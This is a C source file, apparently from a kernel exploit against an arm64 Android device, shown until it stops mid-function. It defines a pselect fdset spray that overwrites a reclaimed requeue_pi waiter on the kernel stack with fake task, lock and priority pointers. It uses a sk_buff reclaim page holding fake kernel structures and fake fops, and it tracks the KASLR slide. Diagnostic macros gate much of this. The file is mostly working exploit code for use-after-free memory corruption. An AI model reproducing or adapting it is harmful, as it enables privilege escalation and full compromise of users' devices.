#include "common.h"

#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE) && \
    RMG_DIAG_READINESS_THREAD_SETUP_TRACE && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
#define RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE 1
#endif

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
static void readiness_checkpoint_preserve_errno(
    const char *stage, unsigned long long value1,
    unsigned long long value2) {
  int saved_errno = errno;
  rmg_diag_checkpoint(stage, value1, value2);
  errno = saved_errno;
}

#endif

#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    ((!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
     (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
      !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
      !RMG_DIAG_UCLAMP_TRIGGER_ONLY))
#error "passive COW observer requires COW_TRACE and COW_ONLY or guarded PI uclamp mode"
#endif
#endif

#if defined(RMG_DIAG_COW_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_COW_HELPER_WCHAN_TRACE
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
    !defined(RMG_DIAG_COW_NO_SCHED_SETATTR) || \
    !RMG_DIAG_COW_NO_SCHED_SETATTR || \
    !defined(RMG_DIAG_PI_HELPER_STATE_TRACE) || \
    !RMG_DIAG_PI_HELPER_STATE_TRACE || \
    !defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) || \
    !RMG_DIAG_LIVE_HELPER_WCHAN_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
    (defined(RMG_DIAG_LIVE_WCHAN_TRACE) && RMG_DIAG_LIVE_WCHAN_TRACE)
#error "COW helper wchan tracing requires no-sched COW-only helper-state tracing"
#endif
#endif

#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE) && \
    RMG_DIAG_PI_HELPER_STATE_TRACE
#if (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
     !RMG_DIAG_PASSIVE_COW_OBSERVER || \
     !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE) && \
    (!defined(RMG_DIAG_COW_HELPER_WCHAN_TRACE) || \
     !RMG_DIAG_COW_HELPER_WCHAN_TRACE)
#error "PI helper state trace requires guarded PI/uclamp or COW helper-wchan tracing"
#endif
#define RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE 1
#endif

#if defined(RMG_DIAG_LIVE_WCHAN_TRACE) && RMG_DIAG_LIVE_WCHAN_TRACE
#if !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
    !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
    (defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY)
#error "live D-state wchan trace requires guarded PI/uclamp COW mode"
#endif
#endif

#if defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) && \
    RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE
#if !defined(RMG_DIAG_LIVE_WCHAN_TRACE) || !RMG_DIAG_LIVE_WCHAN_TRACE || \
    !defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
#error "live helper syscall trace requires live wchan and helper-state tracing"
#endif
#endif

#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
#if !defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE) || \
    ((!defined(RMG_DIAG_LIVE_WCHAN_TRACE) || \
      !RMG_DIAG_LIVE_WCHAN_TRACE) && \
     (!defined(RMG_DIAG_COW_HELPER_WCHAN_TRACE) || \
      !RMG_DIAG_COW_HELPER_WCHAN_TRACE) && \
     (!defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) || \
      !RMG_DIAG_COW_ACTIVE_WCHAN_TRACE || \
      !defined(RMG_DIAG_COW_ACTIVE_WCHAN_SPARSE) || \
      !RMG_DIAG_COW_ACTIVE_WCHAN_SPARSE))
#error "live helper wchan trace requires live or sparse active COW wchan tracing"
#endif
#endif

#if defined(RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT) && \
    RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT
#if !defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) || \
    !RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE || \
    !defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) || \
    !RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
#error "pselect helper snapshot requires helper syscall and wchan traces"
#endif
#endif

#if defined(RMG_DIAG_LIVE_WCHAN_DURABLE_CHECKPOINT) && \
    RMG_DIAG_LIVE_WCHAN_DURABLE_CHECKPOINT
#if !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
    !defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) || \
    !RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
#error "durable live wchan checkpoints require durable helper wchan tracing"
#endif
#endif

#if (defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY) || \
    (defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && \
     RMG_DIAG_PASSIVE_COW_OBSERVER)
#define RMG_DIAG_READINESS_STATE_TRACE 1
#endif

#if defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY && \
    defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
    RMG_DIAG_UCLAMP_TRIGGER_ONLY && \
    defined(RMG_DIAG_FOPS_READBACK_ONLY) && \
    RMG_DIAG_FOPS_READBACK_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
#define RMG_DIAG_GUARDED_PI_UCLAMP_TRACE 1
#endif

#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
#if !defined(RMG_DIAG_GUARDED_PI_UCLAMP_TRACE) || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL || \
    !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
    (defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY)
#error "active wchan sampling requires every-poll guarded PI COW tracing"
#endif
#endif

#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_SPARSE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_SPARSE
#if !defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) || \
    !RMG_DIAG_COW_ACTIVE_WCHAN_TRACE || \
    !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE
#error "sparse active wchan tracing requires active wchan and per-sample COW tracing"
#endif
#endif

#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
#if ((!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
     !defined(RMG_DIAG_GUARDED_PI_UCLAMP_TRACE)) || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL
#error "per-sample COW tracing requires every-poll passive observation in COW-only or guarded PI/uclamp mode"
#endif
#endif

#if defined(RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY) && \
    RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE
#error "core_ctl snapshot tracing requires per-sample COW tracing"
#endif
#endif

#if defined(RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS) && \
    RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE || \
    !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
    !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY)
#error "core_ctl mask gating requires per-sample PI/uclamp probe-only mode"
#endif
#endif

#if defined(RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES) && \
    RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE || \
    !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
    !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
    !defined(RMG_DIAG_PI_PRE_CMP_MASK_GATE) || \
    !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
    !defined(RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER) || \
    !RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER || \
    !defined(RMG_DIAG_PASSIVE_COW_HELPER_CORE) || \
    RMG_DIAG_PASSIVE_COW_HELPER_CORE < 0 || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY)
#error "core_ctl role gating requires the bounded dynamic PI/uclamp diagnostic"
#endif
#endif

#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE
#error "consumer state tracing requires per-sample COW tracing"
#endif
#endif

#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL) && \
    RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL
#if ((!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
     !defined(RMG_DIAG_GUARDED_PI_UCLAMP_TRACE)) || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER
#error "every-poll passive observer requires COW-only or guarded PI/uclamp passive tracing"
#endif
#endif

#if defined(RMG_DIAG_COW_MPROTECT_DELAY_USEC) && \
    RMG_DIAG_COW_MPROTECT_DELAY_USEC > 0
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    ((!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
     (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
      !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
      !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
      !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
      !RMG_DIAG_FOPS_READBACK_ONLY || \
      !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG))
#error "mprotect delay requires COW-only or fully guarded PI/uclamp readback tracing"
#endif
#if RMG_DIAG_COW_MPROTECT_DELAY_USEC > 1000000
#error "COW mprotect delay must not exceed one second"
#endif
#endif

#if defined(RMG_DIAG_CFI_POINTER_READBACK_ONLY) && \
    RMG_DIAG_CFI_POINTER_READBACK_ONLY
#define PSELECT_CFI_ROUTE_ATTEMPTS 1
#elif ((defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY) || \
     (defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY) || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_PIPE_PHYSRW_ONLY) && \
      RMG_DIAG_PIPE_PHYSRW_ONLY)) && \
    defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
#define PSELECT_CFI_ROUTE_ATTEMPTS 1
#elif defined(APP_PAYLOAD) && APP_PAYLOAD
#define PSELECT_CFI_ROUTE_ATTEMPTS 4
#else
#define PSELECT_CFI_ROUTE_ATTEMPTS 1
#endif

/* A readiness-route retry only repeats the bounded COW/PI gate. A successful
 * gate still follows the independently compiled proof-only CFI/pipe path. */
#ifndef RMG_DIAG_READINESS_ROUTE_ATTEMPTS
#define RMG_DIAG_READINESS_ROUTE_ATTEMPTS PSELECT_CFI_ROUTE_ATTEMPTS
#endif
#if RMG_DIAG_READINESS_ROUTE_ATTEMPTS < 1 || \
    RMG_DIAG_READINESS_ROUTE_ATTEMPTS > 4
#error "readiness-route attempts must be between one and four"
#endif

atomic_int cfi_stage_done;
int skip_cfi_stage;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int fops_backing_retention_required;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;

#if (defined(RMG_DIAG_FOPS_READBACK_ONLY) && \
     RMG_DIAG_FOPS_READBACK_ONLY) || \
    (defined(RMG_DIAG_CFI_POINTER_READBACK_ONLY) && \
     RMG_DIAG_CFI_POINTER_READBACK_ONLY)
static int try_fake_fops_slots_readback(uint32_t *mismatch_mask_out,
                                       uint64_t expected_llseek);
static int try_ashmem_fops_readback(void);
#endif

static int route_delay_usec(int attempt) {
  const char *forced = getenv("PSELECT_DELAY_USEC");
  if (forced && *forced) {
    char *end = NULL;
    errno = 0;
    long value = strtol(forced, &end, 0);
    if (!errno && end != forced && !*end && value >= 0 && value <= 1000000) {
#if defined(APP_PAYLOAD) && APP_PAYLOAD
      static const int offsets[] = {0, 5000, 0, 5000};
      size_t index = (size_t)(attempt - 1) %
                     (sizeof(offsets) / sizeof(offsets[0]));
      return (int)value + offsets[index];
#else
      return (int)value;
#endif
    }
  }
  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };

  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  return delays[(attempt - 1) % count];
}

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

#if defined(ROUTE_READINESS_SPRAY) && ROUTE_READINESS_SPRAY

/* Readiness-bitmap spray for kernels where the reclaimed requeue_pi waiter
 * slot overlaps the pselect *result* fdsets instead of the copied input
 * fdsets (see target.h for the r9q frame arithmetic). The waiter qwords are
 * res_in words 0..4 (must stay zero) and res_out words 0..4. res_out word1
 * is the writability bitmap of fds 64..127 and lands on waiter->task, word2
 * (fds 128..191) on waiter->lock, word3 (fds 192..255) on waiter->prio.
 * A set bit is an empty pipe write end (POLLOUT), a clear bit is a pipe
 * read end (never POLLOUT). pselect returns immediately because the
 * writable fds are ready, and the result words persist on the waiter
 * thread's kernel stack after the return, so the consumer's sched_setattr
 * walks the stale spray with no race. set_fd_set copies res_out back to
 * the userspace out-set, which doubles as an exact verification. */
#define ROUTE_CRAFT_TASK_WORD 1
#define ROUTE_CRAFT_LOCK_WORD 2
#define ROUTE_CRAFT_PRIO_WORD 3
#define ROUTE_CRAFT_PRIO_VALUE 3
#define ROUTE_CRAFT_PRIO_BITS 2
#define ROUTE_CRAFT_LOW_FD 64
#define ROUTE_CRAFT_HIGH_FD 320
#define ROUTE_CRAFT_PARK_FD 320
#define ROUTE_CRAFT_SPIN_ITERATIONS 5000000
#define ROUTE_CRAFT_SPRAY_TRIES 3

static int route_craft_parked[2 * 192];
static size_t route_craft_parked_count;

static void route_craft_close_all(void) {
  for (size_t i = 0; i < route_craft_parked_count; i++) {
    if (route_craft_parked[i] >= 0) {
      close(route_craft_parked[i]);
      route_craft_parked[i] = -1;
    }
  }
  route_craft_parked_count = 0;
  for (int fd = ROUTE_CRAFT_LOW_FD; fd < ROUTE_CRAFT_HIGH_FD; fd++) {
    close(fd);
  }
}

static int route_craft_reserve_range(void) {
  int null_fd = open("/dev/null", O_RDONLY | O_CLOEXEC);
  if (null_fd < 0) {
    pr_error("route craft /dev/null errno=%d\n", errno);
    return 0;
  }
  for (int fd = ROUTE_CRAFT_LOW_FD; fd < ROUTE_CRAFT_HIGH_FD; fd++) {
    if (fcntl(fd, F_GETFD) != -1) {
      /* Preserve any live occupant (for example the sk_buff reclaim
       * socketpair that keeps the sprayed kernel page alive) at a high fd. */
      int moved = fcntl(fd, F_DUPFD, ROUTE_CRAFT_PARK_FD);
      if (moved < 0) {
        pr_error("route craft preserve fd=%d errno=%d\n", fd, errno);
        close(null_fd);
        return 0;
      }
    }
    if (dup2(null_fd, fd) < 0) {
      pr_error("route craft reserve fd=%d errno=%d\n", fd, errno);
      close(null_fd);
      return 0;
    }
  }
  close(null_fd);
  return 1;
}

/* SELECT-geometry craft: DATA-pipes for the res_in spray. A set bit gets a
 * read-end with 1 byte pending (POLLIN), a clear bit an empty read-end.
 * The write-ends stay parked open so the data remains readable. */
static int route_craft_place_data_word(int word, uint64_t value, size_t bits) {
  int base = word * 64;
  for (size_t bit = 0; bit < bits; bit++) {
    int target = base + (int)bit;
    int readable = (int)((value >> bit) & 1ULL);
    int pipefd[2];
    if (!readable) {
      /* Only place pipes at the SET bits: a pipe at every fd would
       * clobber the other family's pipes at overlapping positions. The
       * cleared positions keep the /dev/null reserve (unwatched). */
      continue;
    }
    if (pipe2(pipefd, O_CLOEXEC) < 0) {
      pr_error("route craft pipe2 errno=%d\n", errno);
      return 0;
    }
    if (fcntl(pipefd[0], F_SETPIPE_SZ, 2 * PAGE_SIZE) < 0) {
      pr_error("route craft shrink pipe errno=%d\n", errno);
      close(pipefd[0]);
      close(pipefd[1]);
      return 0;
    }
    if (readable) {
      char c = 'x';
      if (write(pipefd[1], &c, 1) != 1) {
        pr_error("route craft write errno=%d\n", errno);
        close(pipefd[0]);
        close(pipefd[1]);
        return 0;
      }
    }
    /* The READ end goes to the target fd; the write end stays parked. */
    if (dup2(pipefd[0], target) < 0) {
      pr_error("route craft dup2 fd=%d errno=%d\n", target, errno);
      close(pipefd[0]);
      close(pipefd[1]);
      return 0;
    }
    if (pipefd[0] != target) {
      close(pipefd[0]);
    }
    route_craft_parked[route_craft_parked_count++] = pipefd[1];
  }
  return 1;
}

static int route_craft_place_word(int word, uint64_t value, size_t bits) {
  int base = word * 64;
  for (size_t bit = 0; bit < bits; bit++) {
    int target = base + (int)bit;
    int writable = (int)((value >> bit) & 1ULL);
    int pipefd[2];
    if (!writable) {
      /* Only place pipes at the SET bits (see place_data_word). */
      continue;
    }
    if (pipe2(pipefd, O_CLOEXEC) < 0) {
      pr_error("route craft pipe2 errno=%d\n", errno);
      return 0;
    }
    if (fcntl(pipefd[0], F_SETPIPE_SZ, 2 * PAGE_SIZE) < 0) {
      pr_error("route craft shrink pipe errno=%d\n", errno);
      close(pipefd[0]);
      close(pipefd[1]);
      return 0;
    }
    int place = writable ? pipefd[1] : pipefd[0];
    int keep = writable ? pipefd[0] : pipefd[1];
    if (dup2(place, target) < 0) {
      pr_error("route craft dup2 fd=%d errno=%d\n", target, errno);
      close(pipefd[0]);
      close(pipefd[1]);
      return 0;
    }
    if (place != target) {
      close(place);
    }
    route_craft_parked[route_craft_parked_count++] = keep;
  }
  return 1;
}

int prepare_route_craft(void) {
  route_craft_close_all();
  if (!route_craft_reserve_range()) {
    return 0;
  }

  if (getenv("READINESS_PAUSE")) {
    /* PSELECT6 GEOMETRY: the asm stub uses pselect6 (syscall 72).
     * __arm64_sys_pselect6(0x10) + __do_sys_pselect6(0x90) = 0xA0
     * before core_sys_select(0x1C0, stack_fds@sp+0x50).
     * stack_fds = SP0 - 0xA0 - 0x1C0 + 0x50 = SP0 - 0x210.
     *
     * Waiter fields in res_writefds:
     *   task SP0-0x168 = res_writefds word 1 (fds 64-127)
     *   lock SP0-0x160 = res_writefds word 2 (fds 128-191)
     *   prio SP0-0x158 = res_writefds word 3 (fds 192-255)
     *
     * WRITE-ready pipes: pipe write-ends (POLLOUT) at the set bits.
     * The write-end of an empty pipe is always writable. */
    if (!route_craft_place_word(1, (uint64_t)fake_task, 64)) {
      return 0;
    }
    if (!route_craft_place_word(2, (uint64_t)fake_lock, 64)) {
      return 0;
    }
    if (!route_craft_place_word(
            3, (uint64_t)(page_base + LOCK_OFF + 0x100), 64)) {
      return 0;
    }
    return 1;
  }

  /* SELECT GEOMETRY (legacy path): see old comments for select-based route. */
  if (!route_craft_place_data_word(3, (uint64_t)fake_lock, 64)) {
    return 0;
  }
  if (!route_craft_place_data_word(2, (uint64_t)text_addr(INIT_TASK), 64)) {
    return 0;
  }
  if (!route_craft_place_data_word(3, (uint64_t)fake_lock, 64)) {
    return 0;
  }
  if (!route_craft_place_data_word(
          4, (uint64_t)(page_base + LOCK_OFF + 0x100), 64)) {
    return 0;
  }
  return 1;
}

static uint64_t route_fdset_word(const fd_set *set, int word) {
  uint64_t value = 0;
  memcpy(&value, (const unsigned char *)set + (size_t)word * sizeof(value),
         sizeof(value));
  return value;
}

static void route_spin_userspace(void) {
  /* Userspace-only spin: any syscall from the waiter thread between the
   * pselect return and the consumer's sched_setattr reuses the kernel
   * stack frames that hold the stale spray. Exit early once the
   * consumer's walk completed (its sched_setattr returned). */
  volatile int sink = 0;
  for (int i = 0; i < ROUTE_CRAFT_SPIN_ITERATIONS; i++) {
    if (atomic_load(&consumer_success)) {
      break;
    }
    sink += i;
  }
  (void)sink;
}

/* Peek the reclaim socket (MSG_PEEK: non-destructive - the queued skbs
 * and the payload page stay alive) and report the words the walk's rb ops
 * modify, so we can see from userspace how far the pi-chain walk got:
 *   [7]  requeue_lock_waiter: fake_lock->waiters.rb_root / rb_leftmost
 *        get &W->tree_entry (a KERNEL STACK VA ffffffc0...).
 *   [11] dequeue_pi/enqueue_pi on the fake task: fake_task->pi_waiters
 *        .rb_root gets the write target (canon_addr), .rb_leftmost gets
 *        &W->pi_tree_entry; rb_erase's rb_change_child also stores the
 *        target into the fake fops' llseek slot.
 * The initial roots are fake_w0 for lock A, fake_w0+0x100 for lock B when
 * dual-lock scanning is enabled, and zero for the fake task's PI tree. */
static int route_payload_canary(const char *stage, int *complete_out) {
  if (complete_out)
    *complete_out = 0;
  int fd = reclaim_receiver_fd();
  if (fd < 0) {
    pr_warning("canary[%s]: no reclaim socket\n",
               stage ? stage : "unknown");
    return 0;
  }
  size_t total = (size_t)SKB_SEND_SIZE * SKB_RECLAIM_SENDS;
  unsigned char *buf = malloc(total);
  if (!buf) {
    pr_warning("canary[%s] peek allocation failed bytes=%zu\n",
               stage ? stage : "unknown", total);
    return 0;
  }
  errno = 0;
  ssize_t n = recv(fd, buf, total, MSG_DONTWAIT | MSG_PEEK);
  int err = errno;
  if (n <= 0) {
    pr_warning("canary[%s] peek ret=%zd errno=%d\n",
               stage ? stage : "unknown", n, err);
    free(buf);
    return 0;
  }
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
  size_t row_capacity = ((size_t)n / ORDER3_SIZE + 1) * 768 + 512;
  char *rows = malloc(row_capacity);
  size_t rows_len = 0;
  if (rows) {
    int header_len = snprintf(
        rows, row_capacity,
        "PAYLOAD-SNAPSHOT-BEGIN stage=%s bytes=%zd requested=%zu "
        "fake_lock=%016zx fake_w0=%016zx fake_task=%016zx "
        "expected_lock_owner=%016zx\n",
        stage ? stage : "unknown", n, total, fake_lock, fake_w0, fake_task,
        (size_t)(fake_task | 1));
    if (header_len > 0)
      rows_len = (size_t)header_len < row_capacity
                     ? (size_t)header_len : row_capacity;
  } else {
    pr_warning("canary[%s] raw snapshot report allocation failed\n",
               stage ? stage : "unknown");
  }
#endif
  int mutated = 0;
  size_t chunks_scanned = 0;
  size_t changed_chunks = 0;
  size_t fops_changed_chunks = 0;
  size_t lock_a_changed_chunks = 0;
  size_t lock_b_changed_chunks = 0;
  size_t task_pi_changed_chunks = 0;
  size_t waiter_a_tree_changed_chunks = 0;
  size_t waiter_a_pi_changed_chunks = 0;
  size_t waiter_a_identity_changed_chunks = 0;
  size_t waiter_a_prio_changed_chunks = 0;
  size_t waiter_b_tree_changed_chunks = 0;
  size_t waiter_b_pi_changed_chunks = 0;
  size_t waiter_b_identity_changed_chunks = 0;
  size_t waiter_b_prio_changed_chunks = 0;
  size_t waiter_field_samples_logged = 0;
  for (size_t pos = 0; pos + ORDER3_SIZE <= (size_t)n; pos += ORDER3_SIZE) {
    chunks_scanned++;
    const unsigned char *c = buf + pos;
    uint64_t lock_root = 0, lock_left = 0, pi_root = 0, pi_left = 0;
    uint64_t fops_owner = 0, llseek = 0;
    uint64_t waiter_tree_pc = 0, waiter_tree_right = 0, waiter_tree_left = 0;
    uint64_t waiter_pi_pc = 0, waiter_pi_right = 0, waiter_pi_left = 0;
    uint64_t waiter_task = 0, waiter_lock = 0, waiter_deadline = 0;
    uint32_t waiter_prio = 0;
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
    uint64_t lock_owner = 0;
#endif
    uint64_t lockb_root = 0, lockb_left = 0;
    uint64_t waiterb_tree_pc = 0, waiterb_tree_right = 0, waiterb_tree_left = 0;
    uint64_t waiterb_pi_pc = 0, waiterb_pi_right = 0, waiterb_pi_left = 0;
    uint64_t waiterb_task = 0, waiterb_lock = 0, waiterb_deadline = 0;
    uint32_t waiterb_prio = 0;
    memcpy(&lock_root, c + LOCK_OFF + 0x08, 8);
    memcpy(&lock_left, c + LOCK_OFF + 0x10, 8);
    memcpy(&pi_root, c + FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, 8);
    memcpy(&pi_left, c + FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 8);
    memcpy(&fops_owner, c + FOPS_TABLE_OFF + FOPS_OWNER_OFF, 8);
    memcpy(&llseek, c + FOPS_TABLE_OFF + FOPS_LLSEEK_OFF, 8);
    memcpy(&lockb_root, c + LOCK_OFF + 0x108, 8);
    memcpy(&lockb_left, c + LOCK_OFF + 0x110, 8);
    memcpy(&waiter_tree_pc, c + W0_OFF + 0x00, 8);
    memcpy(&waiter_tree_right, c + W0_OFF + 0x08, 8);
    memcpy(&waiter_tree_left, c + W0_OFF + 0x10, 8);
    memcpy(&waiter_pi_pc, c + W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF, 8);
    memcpy(&waiter_pi_right,
           c + W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, 8);
    memcpy(&waiter_pi_left,
           c + W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, 8);
    memcpy(&waiter_task, c + W0_OFF + FAKE_WAITER_TASK_OFF, 8);
    memcpy(&waiter_lock, c + W0_OFF + FAKE_WAITER_LOCK_OFF, 8);
    memcpy(&waiter_prio, c + W0_OFF + FAKE_WAITER_PRIO_OFF, 4);
    memcpy(&waiter_deadline, c + W0_OFF + FAKE_WAITER_DEADLINE_OFF, 8);
#if defined(PAYLOAD_DUAL_LOCK_SCAN) && PAYLOAD_DUAL_LOCK_SCAN
    memcpy(&waiterb_tree_pc, c + W0_OFF + 0x100 + 0x00, 8);
    memcpy(&waiterb_tree_right, c + W0_OFF + 0x100 + 0x08, 8);
    memcpy(&waiterb_tree_left, c + W0_OFF + 0x100 + 0x10, 8);
    memcpy(&waiterb_pi_pc,
           c + W0_OFF + 0x100 + FAKE_WAITER_PI_TREE_ENTRY_OFF, 8);
